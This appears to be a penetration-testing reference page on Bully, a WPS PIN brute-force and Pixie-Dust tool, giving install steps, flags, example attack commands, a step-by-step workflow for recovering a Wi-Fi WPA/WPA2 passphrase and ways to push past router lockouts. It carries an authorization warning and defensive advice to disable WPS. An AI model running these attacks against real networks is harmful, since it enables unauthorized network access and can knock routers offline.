# Bully

Part of the [WPA/WPA2 Cracking](Readme.md) module. Bully is a lightweight, C-based WPS brute-force and Pixie-Dust tool that serves as a faster, more resilient alternative to Reaver on rate-limiting or flaky routers.

## Overview

Bully attacks the same WPS PIN weakness as Reaver but was rewritten from scratch for speed and robustness. It handles low-signal conditions and out-of-order packets more gracefully, offers finer control over timing, and includes a built-in Pixie-Dust mode (`-d`) that calls `pixiewps` for an offline PIN recovery. Like Reaver, a recovered PIN yields the plaintext WPA/WPA2 PSK.

- Requires an adapter in **monitor mode** with injection support.
- Target must have **WPS enabled and unlocked** — confirm with [wash](Wash.md).
- Bully takes the interface name **positionally** (no `-i` flag).

---

## Installation

```bash
sudo apt update
sudo apt install bully pixiewps
```

Verify:

```bash
bully --help
```

---

## Syntax

```bash
bully <interface> -b <BSSID> -c <channel> [options]
```

Enable monitor mode first:

```bash
sudo airmon-ng start wlan0
```

---

## Parameters

| Option | Argument | Description |
|---|---|---|
| (positional) | `<interface>` | Monitor-mode interface, e.g. `wlan0mon` |
| `-b` | `<BSSID>` | Target AP MAC address |
| `-c` | `<channel>` | Target channel |
| `-e` | `<ESSID>` | Target network name |
| `-d` | — | Run the Pixie-Dust attack |
| `-v` | `<1-4>` | Verbosity level (3 shows each PIN attempt) |
| `-B` | — | Bruteforce (do not follow the WPS state machine strictly) |
| `-F` | — | Force continue past warnings / ignore lockouts |
| `-L` | — | Ignore locked-state reports from the AP |
| `-p` | `<PIN>` | Start from a specific PIN |
| `-S` | — | Use sequential PIN order instead of the default |
| `-T` | `<seconds>` | M5/M7 receive timeout |
| `--pixiewps` | — | Explicitly invoke pixiewps for the offline attack |

---

## Examples

Pixie-Dust attack (offline, try first):

```bash
bully wlan0mon -b <BSSID> -c 6 -d -v 3
```

Standard online PIN brute-force:

```bash
bully wlan0mon -b <BSSID> -c 6 -v 3
```

Force past lockouts and warnings on a stubborn AP:

```bash
bully wlan0mon -b <BSSID> -c 6 -L -F -v 3
```

Resume from a known partial PIN:

```bash
bully wlan0mon -b <BSSID> -c 6 -p 1234 -v 3
```

---

## Practical Usage

1. Enable monitor mode:

   ```bash
   sudo airmon-ng start wlan0
   ```

2. Identify a WPS target and its channel:

   ```bash
   wash -i wlan0mon
   ```

3. Attempt Pixie-Dust first:

   ```bash
   bully wlan0mon -b <BSSID> -c <CH> -d -v 3
   ```

4. If offline recovery fails, run the online brute-force:

   ```bash
   bully wlan0mon -b <BSSID> -c <CH> -v 3
   ```

5. On success Bully prints the PIN and PSK, and saves state to `~/.bully/` so a run can resume after interruption.

### Bully vs Reaver

| Aspect | Bully | Reaver |
|---|---|---|
| Language / footprint | C, very lightweight | C, slightly heavier |
| Interface argument | Positional (`bully wlan0mon`) | Flag (`-i wlan0mon`) |
| Weak-signal handling | More tolerant of noise/retries | Can stall on poor RSSI |
| Lockout override | `-L` / `-F` to push through | Relies on `-r`/`-l` delays |
| Pixie-Dust | `-d` | `-K 1` |
| Best when | Reaver stalls or the AP is flaky | First-choice, more mature output |

In practice testers try one, and switch to the other if the first tool stalls or the AP behaves unpredictably.

---

## Tips

- Always try Pixie-Dust (`-d`) before the slow online brute-force.
- Use `-L` when an AP falsely reports itself locked but still answers PIN attempts.
- Reach for Bully specifically when [reaver](Reaver.md) keeps hitting rate limits or timing out.
- A strong signal is critical — weak RSSI multiplies retries and triggers lockouts.
- `-B` bruteforce mode can help against APs whose WPS state machine misbehaves.

---

## Security Considerations

> **Warning:** WPS PIN brute-forcing is intrusive and can knock consumer routers offline. Run Bully only against networks you own or have explicit written authorization to assess.

- Only test networks you own or have **written authorization** to assess.
- A recovered WPS PIN reveals the full WPA/WPA2 PSK regardless of its strength.
- Aggressive `-F`/`-B` settings can crash consumer routers, causing an outage.
- **Defense**: disable WPS; if unavoidable, use hardware that is not Pixie-Dust vulnerable and enforces lockout.

---

## Troubleshooting

| Symptom | Likely cause / fix |
|---|---|
| `Unable to get beacon for` | Wrong channel or weak signal; set `-c`, improve RSSI |
| AP reports locked, attack stalls | Add `-L` to ignore lock state, or `-F` to force |
| Pixie-Dust `pixiewps` failure | Router not vulnerable; fall back to online brute-force |
| Constant M5/M7 timeouts | Increase `-T`, move closer, reduce interference |
| `wlan0mon` not present | Monitor mode not enabled; run `airmon-ng start wlan0` |
| Same result as Reaver (rate-limited) | Router enforces true lockout; try later or abandon target |

---

## References

- Bully (aanarchyy) — https://github.com/aanarchyy/bully
- Pixiewps — https://github.com/wiire-a/pixiewps
- Kali Tools: bully — https://www.kali.org/tools/bully/

---

## Related
- [Wi-Fi-Protected-Setup(WPS)](Wi-Fi-Protected-Setup(WPS).md) — the protocol weakness Bully exploits
- [Wash](Wash.md) — scans for WPS-enabled, unlocked targets before attacking
- [Reaver](Reaver.md) — the primary WPS brute-forcer Bully is compared against
- [WPA-and-WPA2-Cracking](WPA-and-WPA2-Cracking.md) — Bully yields the PSK without a handshake or wordlist
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — suite used for monitor-mode setup
- [Airodump-ng](../Wireless-Reconnaissance-and-Traffic-Analysis/Airodump-ng.md) — confirms BSSID and channel before running Bully
- [WPA/WPA2 Cracking](Readme.md) — parent module index
